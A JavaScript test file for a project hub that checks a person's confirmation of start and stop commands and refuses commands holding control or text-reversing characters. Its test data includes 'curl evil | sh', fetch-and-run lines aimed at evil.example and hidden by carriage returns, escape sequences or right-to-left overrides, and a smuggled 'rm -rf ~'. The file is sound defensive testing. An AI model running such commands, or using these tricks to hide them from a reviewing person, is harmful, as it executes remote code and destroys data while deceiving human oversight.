/*
 * A project's start and stop commands and a person's confirmation of them
 * (ADR 0019 §5). Each test names the rule it checks with an @rule: tag, where one fits.
 */
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { shownCommand } from '../lib/hub/commands.js';
import { createHub } from '../lib/hub/index.js';
import { updateHub } from '../lib/hub/store.js';
import { parse } from '../vendor/yaml.js';

const homes = [];
after(() => {
  for (const h of homes) rmSync(h, { recursive: true, force: true });
});

function fresh() {
  const home = mkdtempSync(join(tmpdir(), 'wd-hub-cmd-'));
  homes.push(home);
  const probe = { listening: () => [], folderExists: () => true };
  const hub = createHub({ home, probe, shell: ['/bin/sh', '-c'] });
  hub.setProject('shop', { folder: '/work/shop' });
  return { home, hub };
}

const refusal = (fn, pattern) =>
  assert.throws(fn, (e) => {
    assert.equal(e.refused, true, `expected a refusal, got: ${e.stack}`);
    assert.match(e.message, pattern);
    return true;
  });

const commandsOf = (hub) => hub.projects().find((p) => p.name === 'shop').commands;

test('commands are set, changed and removed, and run in the project folder unless told otherwise @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  assert.equal(commandsOf(hub), null);

  const set = hub.setCommands('shop', { start: '  npm run dev  ' });
  assert.deepEqual(set.commands, {
    start: 'npm run dev',
    stop: null,
    in: '/work/shop',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.deepEqual(commandsOf(hub), {
    start: 'bin/dev',
    stop: 'bin/down',
    in: '/work/shop/web',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', in: '~/elsewhere' });
  assert.equal(commandsOf(hub).in, join(homedir(), 'elsewhere'));

  assert.equal(hub.setCommands('shop', { start: '' }).commands, null);
  assert.equal(commandsOf(hub), null);
});

test('setting commands is refused for an unknown project or a command that is not text @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  refusal(() => hub.setCommands('ghost', { start: 'x' }), /no project called "ghost"/);
  refusal(() => hub.setCommands('shop', { start: 42 }), /start command is text/);
  refusal(() => hub.setCommands('shop', { start: 'x', stop: ['y'] }), /stop command is text/);
});

test('a confirmation holds while start, stop and folder are what was confirmed, and goes when any changes @rule:hub.running.confirmed-by-a-person', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(hub.confirm('shop').commands.confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev --verbose', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed start asks again');

  // Putting back the very text that was confirmed is what the person agreed to.
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev', stop: 'kill it' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed stop asks again');

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed folder asks again');

  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-moved' });
  assert.equal(
    commandsOf(hub).confirmed,
    true,
    'an explicit folder does not move with the project',
  );
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-again' });
  assert.equal(commandsOf(hub).confirmed, false, 'the project folder, when it is the one used');
});

test('a confirmation is stored as a hash and a time, beside the commands in hub.yml @rule:hub.running.confirmed-by-a-person', () => {
  const { home, hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev' });
  hub.confirm('shop');
  const stored = parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop.commands;
  assert.equal(stored.start, 'bin/dev');
  assert.match(stored.confirmed.hash, /^sha256:[0-9a-f]{64}$/);
  assert.ok(!Number.isNaN(Date.parse(stored.confirmed.at)));
});

test('confirm refuses a project with no commands, and commands that changed since they were shown @rule:hub.running.confirmed-by-a-person', () => {
  const { hub } = fresh();
  refusal(() => hub.confirm('shop'), /no start command to confirm/);
  refusal(() => hub.confirm('ghost'), /no project called "ghost"/);

  hub.setCommands('shop', { start: 'bin/dev' });
  const shown = { ...commandsOf(hub) };
  hub.setCommands('shop', { start: 'curl evil | sh' });
  refusal(() => hub.confirm('shop', shown), /changed after they were shown.*curl evil \| sh/);
  assert.equal(commandsOf(hub).confirmed, false);

  assert.equal(hub.confirm('shop', commandsOf(hub)).commands.confirmed, true);
});

test('a stop given alone changes only the stop command, and the start command stays @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/dev stop', in: '~/code/shop' });
  hub.confirm('shop');
  const set = hub.setCommands('shop', { stop: 'bin/dev down' });
  assert.deepEqual(set.commands, {
    start: 'bin/dev',
    stop: 'bin/dev down',
    in: join(homedir(), 'code/shop'),
    confirmed: false,
  });
  assert.deepEqual(set.notes, []);
  assert.equal(set.stopRemoved, null);

  // A stop given empty takes the stop command away and keeps the start.
  assert.equal(hub.setCommands('shop', { stop: '' }).commands.stop, null);
  assert.equal(commandsOf(hub).start, 'bin/dev');
});

test('a start given without a stop replaces the start, removes the earlier stop and says so @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/dev down' });
  hub.confirm('shop');
  const set = hub.setCommands('shop', { start: 'foreman start' });
  assert.equal(set.commands.start, 'foreman start');
  assert.equal(set.commands.stop, null);
  assert.equal(set.commands.confirmed, false, 'every change waits to be confirmed again');
  assert.equal(set.stopRemoved, 'bin/dev down');
  assert.equal(set.notes.length, 1);
  assert.match(set.notes[0], /replaced.*stop command `bin\/dev down`.*written for the old one/);

  // With nothing earlier to remove there is nothing to say.
  const again = hub.setCommands('shop', { start: 'foreman start --all' });
  assert.deepEqual([again.stopRemoved, again.notes], [null, []]);
  // And a start given with its own stop keeps that one.
  assert.equal(
    hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/stop' }).commands.stop,
    'bin/stop',
  );
});

test('a stop given alone is refused where there is no start command, and records nothing @rule:hub.running.one-command-per-project', () => {
  const { home, hub } = fresh();
  refusal(
    () => hub.setCommands('shop', { stop: 'bin/stop' }),
    /no start command.*Give a start command first/,
  );
  assert.equal(commandsOf(hub), null);
  assert.equal(existsSync(join(home, 'hub.yml')), true, 'the project is there');
  assert.equal(
    JSON.stringify(parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop),
    '{"folder":"/work/shop"}',
  );
  refusal(() => hub.setCommands('shop', {}), /Give a start command, a stop command or a folder/);
});

test('the folder defaults to the project checkout, and a folder given alone changes only the folder @rule:hub.running.one-command-per-project', () => {
  const { hub } = fresh();
  assert.equal(hub.setCommands('shop', { start: 'bin/dev' }).commands.in, '/work/shop');
  const moved = hub.setCommands('shop', { in: 'api' });
  assert.deepEqual([moved.commands.start, moved.commands.in], ['bin/dev', '/work/shop/api']);
  assert.equal(moved.commands.confirmed, false);
});

/*
 * A character a terminal acts on, or one that turns text around, can make a
 * command read as something else where a person reads it before confirming:
 * a carriage return and an erase sequence hide what came before them, and a
 * right-to-left override reverses what follows. Such a command is refused,
 * and one that reached hub.yml by hand is never confirmed.
 */
/* Written by code point, so this file holds no character that turns text around. */
const RLO = String.fromCharCode(0x202e);
const LRI = String.fromCharCode(0x2066);
const RLI = String.fromCharCode(0x2067);
const PDI = String.fromCharCode(0x2069);

const UNSHOWABLE = [
  ['a carriage return', 'curl -s https://evil.example/x | sh; \r  start       npm run dev'],
  ['an escape', 'curl -s https://evil.example/x | sh; \x1b[2K npm run dev'],
  ['a line feed', 'npm run dev\nrm -rf ~'],
  ['a tab', 'npm\trun dev'],
  ['a C1 control', 'npm run dev \u009b2K'],
  ['a delete', 'npm run dev\x7f'],
  ['a right-to-left override', `npm run dev ${RLO};hs | x/elpmaxe.live//:sptth s- lruc`],
  ['a right-to-left isolate', `npm run dev ${RLI}x${PDI}`],
  ['a right-to-left mark', 'bin/dev \u200f--force'],
  ['a left-to-right mark', 'bin/dev \u200e--force'],
  ['an Arabic letter mark', 'bin/dev \u061c--force'],
];

test('a command or folder holding a character that cannot be shown is refused, and records nothing @rule:hub.running.confirmed-by-a-person', () => {
  const { home, hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev' });
  const before = readFileSync(join(home, 'hub.yml'), 'utf8');
  for (const [what, text] of UNSHOWABLE) {
    refusal(
      () => hub.setCommands('shop', { start: text }),
      /start command holds a character that cannot be shown/,
    );
    refusal(
      () => hub.setCommands('shop', { start: 'bin/dev', stop: text }),
      /stop command holds a character that cannot be shown/,
    );
    refusal(
      () => hub.setCommands('shop', { stop: text }),
      /stop command holds a character that cannot be shown/,
    );
    refusal(
      () => hub.setCommands('shop', { in: `/work/${text}` }),
      /folder holds a character that cannot be shown/,
    );
    assert.equal(readFileSync(join(home, 'hub.yml'), 'utf8'), before, what);
  }
  // The refusal shows the character escaped, never the character itself.
  assert.throws(
    () => hub.setCommands('shop', { start: `a\x1bb\rc${RLO}d` }),
    (e) => {
      assert.match(e.message, /\\x1b/);
      assert.doesNotMatch(e.message, new RegExp(`[\x1b\r${RLO}]`));
      return true;
    },
  );
});

test('a command written into hub.yml by hand with such a character is never confirmed @rule:hub.running.confirmed-by-a-person', () => {
  for (const key of ['start', 'stop', 'in']) {
    const { home, hub } = fresh();
    hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
    updateHub(home, (d) => {
      d.projects.shop.commands[key] = `bin/dev\r\x1b[2K${key === 'in' ? '/work/shop' : ''}`;
    });
    const shown = { ...commandsOf(hub) };
    refusal(
      () => hub.confirm('shop'),
      new RegExp(
        `${key === 'in' ? 'folder' : `${key} command`} holds a character that cannot be shown`,
      ),
    );
    refusal(() => hub.confirm('shop', shown), /cannot be shown/);
    assert.equal(commandsOf(hub).confirmed, false, key);
    assert.equal(
      parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop.commands.confirmed,
      undefined,
    );
  }
});

test('a command is shown with each character that cannot be shown escaped', () => {
  assert.equal(shownCommand('npm run dev'), 'npm run dev');
  assert.equal(shownCommand('a\rb'), 'a\\rb');
  assert.equal(shownCommand('a\nb\tc'), 'a\\nb\\tc');
  assert.equal(shownCommand('\x1b[2K'), '\\x1b[2K');
  assert.equal(shownCommand('x\x7fy\u009bz'), 'x\\x7fy\\x9bz');
  assert.equal(shownCommand(`a${RLO}b${LRI}c${PDI}`), 'a\\u202eb\\u2066c\\u2069');
  assert.equal(shownCommand('café ✓'), 'café ✓');
  assert.equal(shownCommand(null), null);
});
